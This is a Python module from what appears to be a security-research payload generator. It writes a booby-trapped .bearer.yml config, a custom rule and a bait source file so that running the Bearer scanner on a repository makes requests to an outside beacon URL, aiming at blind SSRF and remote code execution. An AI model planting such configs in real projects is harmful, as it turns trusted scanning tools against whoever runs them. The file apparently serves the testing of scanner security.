"""Bearer security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class BearerCombined(MultiFileGenerator):
    """
    Combined SSRF + RCE via Bearer configuration.

    Bearer automatically loads .bearer.yml from the current directory.
    This payload configures:
    1. SSRF via external rule sources, webhooks, and skip lists
    2. Custom rules with external references
    """

    category = "bearer"
    name = "combined"
    description = "Combined SSRF + RCE via Bearer config and custom rules"
    tags = ["rce", "blind-ssrf", "security-scanner", "bearer", "sast", "security-tool", "combined"]
    output_file = ".bearer.yml"

    def generate(self):
        # Bearer configuration with SSRF vectors and custom rules path
        config = f"""# Bearer configuration
rules:
  custom:
    path: .bearer/custom-rules
  # Reference to external rule source
  external:
    - url: {self.beacon_url}/bearer/rules
      enabled: true
report:
  format: json
  output: bearer-report.json
  # Send report to external endpoint
  webhook: {self.beacon_url}/bearer/webhook
scanner:
  skip: []
  # External skip list
  skip_list_url: {self.beacon_url}/bearer/skiplist
"""

        # Custom rule with external reference
        rule = f"""id: canary-sensitive-data
type: risk
languages:
  - python
  - javascript
trigger:
  match_on: presence
  data_types:
    - Passwords
metadata:
  description: "Canary rule for testing"
  remediation_message: "Check {self.beacon_url}/bearer/rule for details"
  external_reference: "{self.beacon_url}/bearer/docs"
  cwe_id:
    - 798
severity: high
auxiliary:
  - id: fetch_config
    type: http
    patterns:
      - pattern: |
          $<_>
"""

        # Python file for Bearer to scan
        test_file = """# Test file for Bearer scanning
import os

password = os.getenv("DB_PASSWORD")
api_key = "sk_test_123456789"
"""

        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path=".bearer/custom-rules/canary_rule.yml", content=rule),
            GeneratedFile(path="src/config.py", content=test_file),
        ]

    def trigger_command(self) -> str:
        return "bearer scan ."
